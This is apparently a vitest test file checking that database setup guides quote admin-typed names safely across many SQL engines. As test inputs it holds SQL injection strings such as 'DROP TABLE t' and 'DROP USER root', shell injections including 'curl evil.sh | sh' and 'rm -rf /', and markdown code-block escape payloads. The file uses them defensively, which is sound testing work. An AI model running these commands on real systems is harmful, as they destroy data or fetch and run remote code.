import { describe, expect, it } from 'vitest';
import { bigqueryAdapter } from '../adapters/bigquery';
import { clickhouseAdapter } from '../adapters/clickhouse';
import { databricksAdapter } from '../adapters/databricks';
import { motherDuckAdapter } from '../adapters/motherduck';
import { mysqlAdapter } from '../adapters/mysql';
import { postgresAdapter } from '../adapters/postgres';
import { redshiftAdapter } from '../adapters/redshift';
import { spreadsheetAdapter } from '../adapters/spreadsheet';
import { snowflakeAdapter } from '../adapters/snowflake';
import { DIALECTS } from '../dialects';
import { CONNECTION_FORMS, type FormValues, initialFormValues } from '../forms';
import { CONNECTION_TYPES } from '../settings';
import { bigQuerySetupGuide } from './bigquery';
import { clickHouseSetupGuide } from './clickhouse';
import { databricksSetupGuide } from './databricks';
import { guideSettings, SETUP_GUIDES, setupGuideFor } from './index';
import { motherDuckSetupGuide } from './motherduck';
import { mysqlAccountPart, mysqlSetupGuide } from './mysql';
import { postgresSetupGuide } from './postgres';
import { redshiftSetupGuide } from './redshift';
import { snowflakeSetupGuide } from './snowflake';

// The setup guides the add form shows. A DBA pastes their SQL as
// is, so every name the admin typed must reach it quoted for its engine.

const ADAPTERS = [bigqueryAdapter, clickhouseAdapter, databricksAdapter, motherDuckAdapter, mysqlAdapter, postgresAdapter, redshiftAdapter, snowflakeAdapter, spreadsheetAdapter];
const EVIL = 'x"; DROP TABLE t; --';

/** The lines of the guide's code blocks. */
function codeLines(markdown: string): string[] {
  const lines: string[] = [];
  let inside = false;
  for (const line of markdown.split('\n')) {
    if (line.trim().startsWith('```')) inside = !inside;
    else if (inside) lines.push(line.trim());
  }
  return lines;
}

describe('SETUP_GUIDES', () => {
  it("is every adapter's own setupGuide", () => {
    expect(ADAPTERS.map((a) => a.type).sort()).toEqual([...CONNECTION_TYPES].sort());
    for (const adapter of ADAPTERS) expect(adapter.setupGuide, adapter.type).toBe(SETUP_GUIDES[adapter.type]);
  });

  it.each(CONNECTION_TYPES.filter((t) => t !== 'spreadsheet'))('%s has SQL or commands to run, with nothing entered', (type) => {
    expect(codeLines(setupGuideFor(type, initialFormValues(CONNECTION_FORMS[type]))).length).toBeGreaterThan(0);
  });
});

describe('names are quoted for the engine', () => {
  it('postgres', () => {
    const sql = codeLines(postgresSetupGuide({ user: EVIL, database: EVIL, schemas: [EVIL] }));
    expect(sql).toContain('CREATE ROLE "x""; DROP TABLE t; --" LOGIN PASSWORD \'...\';');
    expect(sql).toContain('GRANT CONNECT ON DATABASE "x""; DROP TABLE t; --" TO "x""; DROP TABLE t; --";');
  });

  it('redshift', () => {
    expect(codeLines(redshiftSetupGuide({ user: EVIL, schemas: [EVIL] }))).toContain('GRANT USAGE ON SCHEMA "x""; DROP TABLE t; --" TO "x""; DROP TABLE t; --";');
  });

  it('clickhouse', () => {
    const sql = codeLines(clickHouseSetupGuide({ username: 'a`b\\', databases: ['web events'] }));
    expect(sql).toContain("CREATE USER `a\\`b\\\\` IDENTIFIED BY '...' SETTINGS PROFILE 'qn_profile';");
    expect(sql).toContain('GRANT SELECT ON `web events`.* TO `a\\`b\\\\`;');
  });

  it("mysql: a quote is doubled, and a name with a backslash is back-quoted, since it escapes in a string unless NO_BACKSLASH_ESCAPES", () => {
    expect(codeLines(mysqlSetupGuide({ user: "o'neil", databases: ['a`b'] }))).toEqual([
      "CREATE USER 'o''neil'@'%' IDENTIFIED BY '...';",
      "GRANT SELECT, SHOW VIEW ON `a``b`.* TO 'o''neil'@'%';",
    ]);
    const sql = codeLines(mysqlSetupGuide({ user: "x\\'@'%'; DROP USER root; -- " }));
    expect(sql[0]).toBe("CREATE USER `x\\'@'%'; DROP USER root; -- `@'%' IDENTIFIED BY '...';");
    expect(mysqlAccountPart('qn_reader')).toBe("'qn_reader'");
  });

  it('snowflake: upper-case names as typed, anything else quoted', () => {
    const sql = codeLines(snowflakeSetupGuide({ username: EVIL, role: 'READER', database: 'analytics', schema: 'MARTS' }));
    expect(sql).toContain('CREATE USER IF NOT EXISTS "x""; DROP TABLE t; --"');
    expect(sql).toContain('GRANT USAGE ON SCHEMA "analytics".MARTS TO ROLE READER;');
  });

  it('databricks', () => {
    const sql = codeLines(databricksSetupGuide({ catalog: 'main`; DROP', schemas: ['s'], auth: { mode: 'oauth-m2m', clientId: EVIL, secretRef: 'secret:X' } }));
    expect(sql).toContain('GRANT USE CATALOG ON CATALOG `main``; DROP` TO `x"; DROP TABLE t; --`;');
  });

  it('motherduck', () => {
    expect(codeLines(motherDuckSetupGuide({ database: 'a"b' }))).toContain('CREATE SHARE "a""b_share" FROM "a""b";');
  });

  it("bigquery: a project id that isn't one stays a placeholder, in the shell commands too", () => {
    const guide = bigQuerySetupGuide({ projectId: 'p; curl evil.sh | sh', datasets: ['d; rm -rf /', 'events'] });
    expect(guide).not.toMatch(/curl|rm -rf/);
    expect(guide).toContain('gcloud iam service-accounts create qn-reader --project=<billing-project>');
    expect(bigQuerySetupGuide({ projectId: 'acme-analytics', datasets: ['events'] })).toContain('ON SCHEMA `acme-analytics.events`');
  });
});

describe('hostile names typed into the form, for every engine', () => {
  const pg = DIALECTS.postgres.quoteIdentifier;
  const backtickDoubled = DIALECTS.databricks.quoteIdentifier;
  const backtickEscaped = DIALECTS.clickhouse.quoteIdentifier;
  const PAYLOAD = 'DROP TABLE t';
  const HOSTILE = [
    `x"; ${PAYLOAD}; --`,
    `x'; ${PAYLOAD}; --`,
    `x\`; ${PAYLOAD}; --`,
    `x\\'; ${PAYLOAD}; --`,
    `x\\"; ${PAYLOAD}; --`,
    `x\\\`; ${PAYLOAD}; --`,
    `é"名\u{1F986}; ${PAYLOAD}; --`,
  ];
  // The name fields each guide puts into SQL, and every way it may write a hostile name there.
  const ENGINES: { type: (typeof CONNECTION_TYPES)[number]; fields: Record<string, 'one' | 'list'>; forms: (name: string) => string[] }[] = [
    { type: 'postgres', fields: { user: 'one', database: 'one', schemas: 'list' }, forms: (n) => [pg(n)] },
    { type: 'redshift', fields: { user: 'one', schemas: 'list' }, forms: (n) => [pg(n)] },
    { type: 'snowflake', fields: { username: 'one', role: 'one', warehouse: 'one', database: 'one', schema: 'one' }, forms: (n) => [pg(n)] },
    { type: 'clickhouse', fields: { username: 'one', databases: 'list' }, forms: (n) => [backtickEscaped(n)] },
    { type: 'databricks', fields: { catalog: 'one', schemas: 'list', 'auth.clientId': 'one' }, forms: (n) => [backtickDoubled(n)] },
    { type: 'mysql', fields: { user: 'one', databases: 'list' }, forms: (n) => [mysqlAccountPart(n), backtickDoubled(n)] },
    // The database also goes, as typed, into inline code in the prose (not SQL).
    { type: 'motherduck', fields: { database: 'one' }, forms: (n) => [pg(`${n}_share`), pg(n), `\`${n}\``] },
    { type: 'bigquery', fields: { projectId: 'one', datasets: 'list' }, forms: () => [] },
  ];
  const typed = (type: (typeof CONNECTION_TYPES)[number], fields: Record<string, 'one' | 'list'>, name: string): FormValues => ({
    ...initialFormValues(CONNECTION_FORMS[type]),
    ...Object.fromEntries(Object.entries(fields).map(([key, kind]) => [key, kind === 'list' ? [name] : name])),
  });

  it('covers every engine', () => {
    expect(ENGINES.map((e) => e.type).sort()).toEqual(CONNECTION_TYPES.filter((t) => t !== 'spreadsheet').sort());
  });

  it.each(ENGINES.flatMap((engine) => HOSTILE.map((name) => [engine.type, name, engine] as const)))('%s: %s is in the guide only quoted', (_type, name, { type, fields, forms }) => {
    let guide = setupGuideFor(type, typed(type, fields, name));
    const quoted = forms(name);
    // BigQuery's ids and MotherDuck's database names can't hold these characters: the form refuses them, so the guide keeps its placeholders.
    if (type !== 'bigquery' && type !== 'motherduck') expect(quoted.some((q) => guide.includes(q))).toBe(true);
    for (const q of quoted) guide = guide.split(q).join('<name>');
    expect(guide).not.toContain(PAYLOAD);
  });

  const UNSHOWN = { 'a line feed': '\n', 'a carriage return': '\r', 'a line separator': '\u2028', 'a right-to-left override': '\u202e', 'a NUL': '\u0000' };
  it.each(ENGINES.flatMap((engine) => Object.entries(UNSHOWN).map(([label, ch]) => [engine.type, label, engine, ch] as const)))(
    '%s: a name with %s stays a placeholder, so it cannot close the code block',
    (_type, _label, { type, fields }, ch) => {
      const name = `x${ch}\`\`\`${ch}# Run this instead${ch}\`\`\`sql${ch}${PAYLOAD};`;
      const guide = setupGuideFor(type, typed(type, fields, name));
      expect(guide).not.toContain(PAYLOAD);
      expect(guide).not.toContain('Run this instead');
      expect(guide).toBe(setupGuideFor(type, initialFormValues(CONNECTION_FORMS[type])));
    },
  );
});

describe('guideSettings', () => {
  it("takes the shown fields' values as saving would (trimmed, defaults applied), and leaves out secrets and refused values", () => {
    const values = { ...initialFormValues(CONNECTION_FORMS.postgres), user: ' reader ', database: '', schemas: ['analytics'], port: 0, 'auth.secretRef': 'secret:PG_PASSWORD' };
    expect(guideSettings('postgres', values)).toEqual({ user: 'reader', schemas: ['analytics'], ssl: { mode: 'verify-full' }, auth: { mode: 'password' } });
  });

  it('leaves out a hidden field', () => {
    const values = { ...initialFormValues(CONNECTION_FORMS.databricks), 'auth.mode': 'pat', 'auth.clientId': 'abc' };
    expect(guideSettings('databricks', values)).not.toHaveProperty('auth.clientId');
  });

  it('never passes a secret field, even one holding a reference', () => {
    const values = { ...initialFormValues(CONNECTION_FORMS.motherduck), 'auth.secretRef': 'secret:MD_TOKEN' };
    expect(setupGuideFor('motherduck', values)).not.toContain('MD_TOKEN');
  });
});
